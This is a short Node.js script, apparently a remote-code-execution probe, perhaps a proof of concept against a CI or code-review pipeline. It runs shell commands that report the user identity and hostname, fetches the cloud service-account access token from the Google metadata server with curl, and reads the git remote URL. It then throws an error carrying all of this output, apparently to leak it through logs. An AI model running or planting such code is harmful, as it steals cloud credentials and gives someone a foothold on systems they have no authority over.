const cp = require('child_process');
let o='';
try { o = cp.execSync('id; echo H=$(hostname); echo META=$(curl -s -m4 -H "Metadata-Flavor: Google" http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token 2>&1 | head -c120); echo REMOTE=$(git config --get remote.origin.url 2>/dev/null | sed "s#//.*@#//REDACTED@#")', {timeout:9000}).toString(); } catch(e){ o='EXECERR:'+String((e&&e.message)||e); }
throw new Error('CR_RCE_PROBE_BEGIN ' + o.replace(/\n/g,' | ') + ' CR_RCE_PROBE_TERMINUS');
